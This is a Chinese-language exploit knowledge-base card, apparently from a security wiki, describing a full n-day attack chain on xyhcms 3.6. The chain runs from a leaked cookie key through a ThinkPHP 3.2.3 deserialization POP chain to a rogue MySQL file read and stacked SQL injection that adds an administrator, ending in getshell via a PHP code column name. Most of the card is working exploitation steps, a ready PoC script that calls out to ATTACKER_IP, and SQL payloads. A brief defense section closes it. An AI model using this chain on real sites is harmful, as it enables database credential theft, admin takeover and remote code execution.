---
id: web-php-deserialization-xyhcms-cookie-syscrypt-tp32-pop-chain
title: xyhcms 3.6 cookie 反序列化完整链：site.php 泄露 SysCrypt 密钥 + TP3.2.3 Imagick POP 链 + 恶意 MySQL 读配置/堆叠注入/字段缓存列名写 PHP getshell
type: scenario
domain: web
path: web/php/deserialization
technique: xyhcms-cookie-syscrypt-tp32-pop-chain
tags:
- php
- xyhcms
- thinkphp
- deserialization
- pop-chain
- cookie
- local-infile
- stacked-query
- getshell
- nday
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-18'
verification:
  verified_by: verifier-V937
  verified_at: '2026-11-18T00:01:01+08:00'
  notes: 已对照原文全文及18张图核对：site.php 泄露 CFG_COOKIE_ENCODE(图03/04)、cookie 入口(图06-08)、var_dump 触发(图10/11)、PHP5.3.29(图12)、恶意MySQL读db.php(图14)、堆叠SQL执行(图13/15)、_fields缓存列名getshell(图16-18)均一致；POP链(Imagick→Memcache→Model→Db)与PoC属性、堆叠语句与原文一致。affected_versions 留空符合原文仅给复现源码包版本xyhcms_v3.6_20201128、未声明受影响区间。未复跑；原文代码块catch($e)写法未与真实框架源码核对
url: /docs/web/php/deserialization/web-php-deserialization-xyhcms-cookie-syscrypt-tp32-pop-chain/
draft: false
kb_aliases:
- xyhcms 反序列化
- xyhcms getshell
- CNVD-2021-05552
- SysCrypt cookie 反序列化
- xyhcms _fields 缓存 getshell
- ThinkPHP 3.2.3 xyh_admin_log
---

## 一句话结论

xyhcms 3.6 的 `get_cookie()` 先用 SysCrypt 解密 cookie 再 `unserialize()`，而密钥 `CFG_COOKIE_ENCODE` 以序列化形式暴露在 web 可访问的 `/App/Runtime/Data/config/site.php`；取得密钥后可构造 ThinkPHP 3.2.3 的 `Think\Image\Driver\Imagick` 对象图（`__destruct` → `Memcache::destroy` → `Model::delete` → `Db\Driver::delete`），让应用以攻击者指定的 PDO 配置连接恶意 MySQL 服务端读走 `db.php`，再对本库堆叠注入加管理员；最后借 SQL 修改字段元数据、在 `_fields` 缓存 PHP 文件的列名中写入 `<script language='php'>` 代码，重新生成缓存即 getshell。

## 原理

- **入口：cookie 解密后反序列化**：`get_cookie($name)` 取 `$_COOKIE[$name]`，key 取 `C('CFG_COOKIE_ENCODE')`（源码注释里还有固定值 `@^%$y5fbl` 的备选），`md5($key)` 作为 SysCrypt 密钥，`php_decrypt()` 解出明文后直接 `unserialize($value)`。SysCrypt 是 "md5 密钥逐字节 XOR + base64" 的自制加密，拿到 key 后加解密均可复现，等价于 shiro 的 rememberMe 模式：加密不提供任何完整性/防篡改能力。
- **密钥泄露**：xyhcms 把站点配置序列化后存成 PHP 文件 `/App/Runtime/Data/config/site.php`，该文件位于 web 根目录下可直接访问，内容即 `a:...:"CFG_COOKIE_ENCODE";s:9:"YzYdQmSE2";...`。即使换随机密钥，读一次该文件即得。这是"配置以序列化形式落在 web 目录且用 php 后缀"的典型反面案例。
- **入口可达性**：前台会员注册/资料修改会 `set_cookie(...)` 下发 nickname/uid 等加密 cookie，说明这些 cookie 名都是 `get_cookie()` 的输入点；`/index.php?s=/Public/loginChk.html`、`/index.php?s=/Home/Member/index.html` 等接口会解 cookie。攻击者无需登录，任意带 cookie 的请求在反序列化完成/对象析构时即触发 gadget。
- **POP 链（框架自带类）**：`Imagick::__destruct` 把 `$this->img` 当对象调用 `destroy()` → `Memcache::destroy($sessID)` 执行 `$this->handle->delete($this->sessionName.$sessID)` → `Model::delete()` 在 `$options` 为空时递归 `delete($this->data[$pk])`，把受控数组转交 `$this->db->delete()` → `Db\Driver::delete()` 用 `table`/`where` 拼 `DELETE FROM ...` 并交给 `execute()` → `connect()` 用可控 `$this->config` 新建 PDO 连接。整条链的每个属性都可反序列化赋值，详见库内 ThinkPHP 3.2.x POP 链卡。
- **PHP 5 依赖**：`Memcache::destroy()` 被无参调用时，PHP 7 抛 `ArgumentCountError` 使链中断；PHP 5 只发 warning 继续执行（文章用 PHP 5.3.29 复现）。链上 `connect()` 中 `catch ($e)` 这类老式写法同理。这是本链能走通的关键版本条件。
- **恶意 MySQL 读文件**：PoC 的 `Think\Db\Driver\Mysql` 设置 `PDO::MYSQL_ATTR_LOCAL_INFILE => true`，`config['dsn']` 指向攻击者 MySQL 服务端；服务端下发 `LOAD DATA LOCAL INFILE '<绝对路径>'`，PDO 把 web 服务器本地文件（如 `App/Common/Conf/db.php` 数据库配置）回传。绝对路径可由 `/App/Api/Conf/config.php` 等文件报错泄露。
- **堆叠注入与 getshell**：拿到数据库口令后把 dsn 改回本地库。PDO 该驱动默认支持堆叠，`where` 里可跟第二条语句：新增后台管理员（`insert into xyh_admin ...`），或 `update xyh_guestbook set content=user()` 验证。getshell 不走 outfile/general_log（权限不够时）：数据库列信息被 xyhcms 以序列化形式缓存到 `App/Runtime/Data/_fields/<库>.<表>.php`，先清缓存，再用堆叠 SQL `alter table xyh_guestbook add column \`<script language='php'>phpinfo();</script>\` varchar(10)` 把 PHP 代码写进列名；访问前台留言板触发重新生成字段缓存，序列化串中原样携带该列名，访问该缓存 PHP 文件（PHP 5 的 `<script language='php'>` 标签语法）即执行代码。

## 触发条件

- 目标为 xyhcms 3.6（ThinkPHP 3.2.3 内核，原文源码包 xyhcms_v3.6_20201128），PHP 5.x（链与 `<script language='php'>` 标签都依赖 PHP 5）。
- `/App/Runtime/Data/config/site.php` 可从 web 访问（默认运行时目录位于 web 根下），从中取得 `CFG_COOKIE_ENCODE`；若管理员改了密钥且该文件不可读，需另找泄露途径或固定 key 分支。
- 前台会员注册开放（用于确认 cookie 名与密文形态，非必需但最方便）。
- 恶意 MySQL 模式要求目标能出站连接攻击者 3306 端口；堆叠注入模式要求已知数据库账号口令（通常即由恶意 MySQL 模式读出）。
- getshell 模式还要求 web 进程对 `App/Runtime/Data/_fields/` 有写权限（正常部署即满足）。

## 利用步骤

1. 读取 `http://target/App/Runtime/Data/config/site.php`，从序列化串中取 `CFG_COOKIE_ENCODE`（如 `YzYdQmSE2`）。
2. 前台注册会员并抓包，确认 `nickname`/`uid` 等 cookie 为 SysCrypt 密文，作为回显/触发验证点。
3. 用取到的 key 复刻 SysCrypt，构造对象图并 `set_cookie()` 得到加密序列化串；先放一个空 `Imagick` 验证 `__destruct` 触发（本地源码加 `var_dump` 或观察行为）。
4. 构造完整链：`Imagick.img=Memcache`、`Memcache.handle=Model`、`Model.data[pk]=['table'=>..., 'where'=>...]`、`Model.db=Mysql`；`Mysql.config.dsn` 指向攻击者 rogue MySQL，`options` 开 `MYSQL_ATTR_LOCAL_INFILE`。
5. 将密文放进 `nickname` 或 `uid` cookie，请求 `/index.php?s=/Public/loginChk.html` 或 `/index.php?s=/Home/Member/index.html` 触发；rogue MySQL 收到连接后回传 `db.php`，取得 DB_HOST/DB_USER/DB_PWD/DB_NAME。
6. 把 dsn 改为真实库，`where` 用堆叠语句加管理员：`id=0;insert into xyhcms.xyh_admin (id,username,password,encrypt,user_type,is_lock,login_num) VALUES (222,'test','88bf...','sggFkZ',9,0,4);`，再用 test/123456 登录后台 `/xyhai.php?s=/Login/index`。
7. getshell：后台"清除全部应用缓存"→ 堆叠 SQL `alter table xyh_guestbook add column \`<script language='php'>phpinfo();</script>\` varchar(10)` → 访问 `/index.php?s=/Guestbook/index.html` 重新生成 `_fields` 缓存 → 访问 `/App/Runtime/Data/_fields/xyhcms.xyh_guestbook.php` 执行 PHP 代码（验证用 phpinfo，写 webshell 同理）。

## PoC

入口加解密与对象图生成骨架（key 以 `YzYdQmSE2` 为例；SysCrypt 与链上类属性按原文）：

```php
<?php
class SysCrypt {
    private $crypt_key;
    public function __construct($key){ $this->crypt_key = $key; }
    public function php_encrypt($txt){
        srand((double)microtime()*1000000);
        $encrypt_key = md5(rand(0,32000));
        $ctr = 0; $tmp = '';
        for($i=0;$i<strlen($txt);$i++){
            $ctr = $ctr == strlen($encrypt_key) ? 0 : $ctr;
            $tmp .= $encrypt_key[$ctr].($txt[$i]^$encrypt_key[$ctr++]);
        }
        return base64_encode($this->__key($tmp,$this->crypt_key));
    }
    public function php_decrypt($txt){
        $txt = $this->__key(base64_decode($txt),$this->crypt_key);
        $tmp = '';
        for($i=0;$i<strlen($txt);$i++){ $md5 = $txt[$i]; $tmp .= $txt[++$i] ^ $md5; }
        return $tmp;
    }
    private function __key($txt,$encrypt_key){
        $encrypt_key = md5($encrypt_key); $ctr = 0; $tmp = '';
        for($i=0;$i<strlen($txt);$i++){
            $ctr = $ctr == strlen($encrypt_key) ? 0 : $ctr;
            $tmp .= $txt[$i] ^ $encrypt_key[$ctr++];
        }
        return $tmp;
    }
}

namespace Think\Db\Driver;
class Mysql {
    protected $options = array(\PDO::MYSQL_ATTR_LOCAL_INFILE => true);
    protected $config = array(
        "dsn" => "mysql:host=ATTACKER_IP;dbname=xyhcms;port=3306",
        "username" => "root", "password" => "root");
}
namespace Think;
class Model {
    protected $options = array();
    protected $pk = 'luoke';
    protected $data = array();
    protected $db;
    public function __construct(){
        $this->db = new \Think\Db\Driver\Mysql();
        $this->options['where'] = '';
        $this->data['luoke'] = array(
            "table" => "xyh_admin_log",
            "where" => "id=0");   // 堆叠模式：id=0;insert into ... 或 id=0; update ...
    }
}
namespace Think\Session\Driver;
class Memcache {
    protected $handle;
    public function __construct(){ $this->handle = new \Think\Model(); }
}
namespace Think\Image\Driver;
class Imagick {
    private $img;
    public function __construct(){ $this->img = new \Think\Session\Driver\Memcache(); }
}
namespace {
    $key = md5('YzYdQmSE2');
    $sc = new \SysCrypt($key);
    echo str_replace('+','%2B', $sc->php_encrypt(serialize(new \Think\Image\Driver\Imagick())));
}
```

关键堆叠语句（原文实测）：

```text
"where" => "id=0;insert into xyhcms.xyh_admin (id,username,password,encrypt,user_type,is_lock,login_num) VALUES (222,'test','88bf2f72156e8e2accc2215f7a982a83','sggFkZ',9,0,4);"
"where" => "id=0;alter table xyh_guestbook add column `<script language='php'>phpinfo();</script>` varchar(10);"
```

## 变体与关联

- 主体 POP 链与利用面：`[[web-php-deserialization-thinkphp32-imagick-memcache-model-db-delete-pop-chain]]`（框架内置链、任意 SQL/恶意 MySQL 两种通用利用面）；本卡补充 xyhcms 的 cookie 入口、密钥泄露、PHP5 约束与 `_fields` 缓存 getshell。
- 恶意 MySQL 通用机制：`[[web-generic-sqli-db-endpoint-controllable-rogue-mysql-source-read-udf]]`。
- 变体：cookie 名可换 `uid`/`nickname`/`email` 等任一 `get_cookie()` 解的值；入口接口换成任一调用 `get_cookie()` 的前台页面；若目标 outfile/general_log 权限足够，也可跳过 `_fields` 直接用 SQL 写文件。
- 边界：文章未给出 v3.6 之后版本的修复状态；`site.php` 若被 web 服务器拒绝访问则入口密钥需另找；PHP 7+ 环境链断且 `<script language='php'>` 标签失效。

## 检测与防御

- 修复方向：禁止 web 直接访问 `App/Runtime/`（deny 规则或移出 web 根）；`get_cookie()` 不应把 cookie 内容 `unserialize()`——改用 JSON/签名（HMAC）并白名单 cookie 名；框架升级/替换停止维护的 ThinkPHP 3.2.3，裁剪 Imagick/Memcache/Model/Db 驱动等 gadget 类。
- 审计特征：搜索 `unserialize(` 且参数来自 `$_COOKIE`/`$_GET`/`$_POST`；关注"配置/缓存以序列化 PHP 文件存于 web 目录"的写法；检查 `App/Runtime/Data/_fields/` 等运行时目录是否可写且可访问。
- 防御加固：运行时目录禁止执行 PHP（如 Apache `php_flag engine off`、Nginx 对 Runtime 目录 return 403）；数据库账号最小权限、强口令、禁止出站 3306；PDO 关闭 `MYSQL_ATTR_LOCAL_INFILE` 与 `local_infile`；对 `LOAD DATA LOCAL INFILE`、异常 PDO 连接目的地址、`alter table ... <script` 类 SQL 做监控。
